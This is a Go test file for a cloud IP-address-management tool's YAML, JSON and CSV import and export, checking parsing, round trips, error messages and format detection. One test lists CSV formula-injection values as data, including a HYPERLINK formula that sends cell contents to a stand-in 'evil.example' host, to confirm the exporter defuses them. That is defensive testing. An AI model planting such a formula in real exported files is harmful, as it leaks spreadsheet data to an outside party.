package transfer

import (
	"fmt"
	"reflect"
	"strings"
	"testing"

	"github.com/Nevana/cloudipam/internal/domain"
)

const sampleYAML = `version: 1
orgs:
  - name: eu.region.acme
    hyperscaler: gcp
    iam:
      - role: roles/ipam.viewer
        members: [group:netops]
    blocks:
      - name: core
        cidr: 10.0.0.0/12
        deletion_protection: true
        stages:
          - stage_type: prod
            cidr: 10.0.0.0/14
            deletion_protection: false
            subnetworks:
              - name: gke-a
                subnet_type: gke
                prefix_length: 20
                labels: {team: platform}
                secondary_ranges:
                  - {name: pods, kind: pods, cidr: 10.4.0.0/16}
`

const sampleCSV = `kind,parent,name,cidr,prefix_length,type,region,cloud_ref,display_name,hyperscaler,description,labels,deletion_protection,members
org,,eu.region.acme,,,,,,,gcp,,,,
binding,eu.region.acme,roles/ipam.viewer,,,,,,,,,,,group:netops
block,eu.region.acme,core,10.0.0.0/12,,,,,,,,,TRUE,
stage,eu.region.acme/core,prod,10.0.0.0/14,,,,,,,,,false,
subnetwork,eu.region.acme/core/prod,gke-a,,20,gke,,,,,,team=platform,,
secondary_range,eu.region.acme/core/prod/gke-a,pods,10.4.0.0/16,,pods,,,,,,,,
`

func ptr[T any](v T) *T { return &v }

// strip drops line numbers, which differ between formats.
func strip(items []Item) []Item {
	out := make([]Item, len(items))
	for i, it := range items {
		it.Line = 0
		out[i] = it
	}
	return out
}

func TestFormatsAgree(t *testing.T) {
	fromYAML, err := Parse("yaml", []byte(sampleYAML))
	if err != nil {
		t.Fatal(err)
	}
	fromCSV, err := Parse("csv", []byte(sampleCSV))
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(strip(fromYAML), strip(fromCSV)) {
		t.Fatalf("yaml and csv differ:\n%+v\n%+v", fromYAML, fromCSV)
	}
	want := []domain.Level{domain.LevelOrg, LevelBinding, domain.LevelBlock, domain.LevelStage, domain.LevelSubnetwork, domain.LevelSecondaryRange}
	for i, it := range fromYAML {
		if it.Level != want[i] {
			t.Errorf("item %d is a %s, want %s", i, it.Level, want[i])
		}
	}
	sub := fromYAML[4]
	if sub.Line != 17 || *sub.PrefixLength != 20 || *sub.Type != "gke" || sub.Labels["team"] != "platform" ||
		PathString(sub.Path) != "eu.region.acme/core/prod/gke-a" {
		t.Errorf("subnetwork item: %+v", sub)
	}
}

func TestRoundTrip(t *testing.T) {
	doc := &Document{Version: 1, Orgs: []*Org{{Name: "corp.internal", Hyperscaler: ptr("aws"), DeletionProtection: ptr(true), Description: ptr("a, \"quoted\" text"),
		IAM: []*Binding{{Role: "roles/ipam.owner", Members: []string{"user:a@corp.example", "group:ops"}}},
		Blocks: []*Block{{Name: "b1", CIDR: ptr("10.0.0.0/8"), DeletionProtection: ptr(false), Labels: domain.Labels{"a": "1", "b": "2"},
			Stages: []*Stage{{StageType: "dev", CIDR: ptr("10.0.0.0/16"),
				Subnetworks: []*Subnetwork{{Name: "s1", SubnetType: ptr("vpc"), CIDR: ptr("10.0.0.0/24"), Region: ptr("eu-central-1"),
					SecondaryRanges: []*SecondaryRange{{Name: "svc", Kind: ptr("services"), CIDR: ptr("10.0.1.0/24")}}}}}}}}}}}
	want := strip(doc.Items())
	for _, f := range Formats {
		out, err := Encode(f, doc)
		if err != nil {
			t.Fatal(f, err)
		}
		got, err := Parse(f, out)
		if err != nil {
			t.Fatalf("%s: %v\n%s", f, err, out)
		}
		if !reflect.DeepEqual(strip(got), want) {
			t.Errorf("%s round trip differs:\n%s\n%+v", f, out, got)
		}
	}
}

func TestCSVFormulaCellsAreDefusedAndRoundTrip(t *testing.T) {
	vals := []string{`=HYPERLINK("https://evil.example/?x="&A2,"Details")`, "+1", "-1", "@SUM(A1)", "\t=x", "'=x", "''+x", "'plain", "'", "=", "a=b", "x'=y"}
	for _, v := range vals {
		doc := &Document{Version: 1, Orgs: []*Org{{Name: "corp.internal", DisplayName: ptr(v), Description: ptr(v)}}}
		out, err := Encode("csv", doc)
		if err != nil {
			t.Fatal(err)
		}
		if csvTrigger(v) && strings.Contains(string(out), ","+v+",") {
			t.Errorf("%q written unprefixed:\n%s", v, out)
		}
		got, err := Parse("csv", out)
		if err != nil {
			t.Fatalf("%q: %v", v, err)
		}
		if *got[0].Description != v || *got[0].DisplayName != v {
			t.Errorf("%q came back as %q / %q", v, *got[0].Description, *got[0].DisplayName)
		}
	}
}

func TestSemicolonCSVWithBOM(t *testing.T) {
	in := "\xef\xbb\xbfkind;parent;name;cidr\r\nblock;eu.region.acme;core;10.0.0.0/12\r\n"
	items, err := Parse("csv", []byte(in))
	if err != nil {
		t.Fatal(err)
	}
	if len(items) != 1 || *items[0].CIDR != "10.0.0.0/12" || items[0].Line != 2 {
		t.Fatalf("%+v", items)
	}
}

func TestErrorsNameTheLine(t *testing.T) {
	cases := []struct{ format, in, want string }{
		{"yaml", "version: 1\norgs:\n  - name: a.b\n    prefix_lenght: 3\n", `line 4: unknown field "prefix_lenght"`},
		{"json", `{"version": 1, "orgs": [{"name": "a.b", "blocks": [{"name": "x", "cidr": 5, "stagez": []}]}]}`, `unknown field "stagez"`},
		{"json", `{"orgs": [`, "invalid JSON"},
		{"yaml", "version: 2\norgs: []\n", "version 2 is not supported"},
		{"yaml", "version: 1\norgs: []\n", "contains no resources"},
		{"csv", "kind,name,colour\n", `unknown column "colour"`},
		{"csv", "kind,parent,name\nblock,,core\n", "line 2: parent of a block must name the org"},
		{"csv", "kind,parent,name\nstage,a/b,prod\nblok,a,x\n", `line 3: kind "blok"`},
		{"csv", "kind,parent,name,hyperscaler\nblock,a,b,gcp\n", "line 2: hyperscaler does not apply to a block"},
		{"csv", "kind,parent,name,labels\nblock,a,b,team\n", "labels must be written key=value"},
		{"csv", "kind,parent,name\nbinding,a,roles/ipam.viewer\n", "members is required"},
		{"csv", "kind,parent,name,prefix_length\nstage,a/b,prod,x\n", `prefix_length "x" is not a number`},
	}
	for _, c := range cases {
		_, err := Parse(c.format, []byte(c.in))
		if err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s %q: got %v, want %q", c.format, c.in, err, c.want)
		}
	}
}

func TestDetectFormat(t *testing.T) {
	cases := []struct{ explicit, name, ct, data, want string }{
		{"yml", "", "", "", "yaml"},
		{"", "estate.CSV", "", "", "csv"},
		{"", "", "application/json; charset=utf-8", "", "json"},
		{"", "", "", ` {"version":1}`, "json"},
		{"", "", "", "kind;parent;name", "csv"},
		{"", "", "", "version: 1", "yaml"},
	}
	for _, c := range cases {
		if got, err := DetectFormat(c.explicit, c.name, c.ct, []byte(c.data)); err != nil || got != c.want {
			t.Errorf("%+v: got %q %v", c, got, err)
		}
	}
	if _, err := DetectFormat("xml", "", "", nil); err == nil {
		t.Error("xml accepted")
	}
}

// Two stages of one type in a block are told apart by name, in every format.
func TestNamedStagesOfOneType(t *testing.T) {
	yamlDoc := `version: 1
orgs:
  - name: eu.region.acme
    hyperscaler: gcp
    blocks:
      - name: core
        cidr: 10.0.0.0/12
        stages:
          - {name: prod-a, stage_type: prod, cidr: 10.0.0.0/14}
          - {name: prod-b, stage_type: prod, cidr: 10.4.0.0/14}
`
	csvDoc := `kind,parent,name,cidr,type,hyperscaler
org,,eu.region.acme,,,gcp
block,eu.region.acme,core,10.0.0.0/12,,
stage,eu.region.acme/core,prod-a,10.0.0.0/14,prod,
stage,eu.region.acme/core,prod-b,10.4.0.0/14,prod,
`
	fromYAML, err := Parse("yaml", []byte(yamlDoc))
	if err != nil {
		t.Fatal(err)
	}
	fromCSV, err := Parse("csv", []byte(csvDoc))
	if err != nil {
		t.Fatal(err)
	}
	var stages []Item
	for _, it := range fromYAML {
		if it.Level == domain.LevelStage {
			stages = append(stages, it)
		}
	}
	if len(stages) != 2 || stages[0].Name() != "prod-a" || stages[1].Name() != "prod-b" ||
		stages[0].Type == nil || *stages[0].Type != "prod" || *stages[1].Type != "prod" {
		t.Fatalf("stages: %+v", stages)
	}
	if !reflect.DeepEqual(strip(fromYAML), strip(fromCSV)) {
		t.Fatalf("yaml and csv differ:\n%+v\n%+v", fromYAML, fromCSV)
	}

	// Exports write the name and the type, and read back the same.
	d := &Document{Version: 1, Orgs: []*Org{{Name: "eu.region.acme", Hyperscaler: ptr("gcp"), Blocks: []*Block{{Name: "core",
		Stages: []*Stage{{Name: "prod-a", StageType: "prod"}, {Name: "prod-b", StageType: "prod"}}}}}}}
	for _, format := range []string{"yaml", "json", "csv"} {
		out, err := Encode(format, d)
		if err != nil {
			t.Fatal(err)
		}
		back, err := Parse(format, out)
		if err != nil {
			t.Fatalf("%s: %v\n%s", format, err, out)
		}
		if n := back[len(back)-1]; n.Name() != "prod-b" || n.Type == nil || *n.Type != "prod" {
			t.Fatalf("%s round trip lost the stage name or type: %+v\n%s", format, n, out)
		}
	}
}

func TestParseRefusesMoreThanMaxItems(t *testing.T) {
	csv := func(n int) []byte {
		var b strings.Builder
		b.WriteString("kind,parent,name,cidr\n")
		for i := range n {
			fmt.Fprintf(&b, "block,acme,b%d,10.%d.%d.0/24\n", i, i/250, i%250)
		}
		return []byte(b.String())
	}
	if _, err := Parse("csv", csv(MaxItems)); err != nil {
		t.Fatalf("%d resources: %v", MaxItems, err)
	}
	if _, err := Parse("csv", csv(MaxItems+1)); err == nil {
		t.Fatalf("%d resources accepted", MaxItems+1)
	}
}
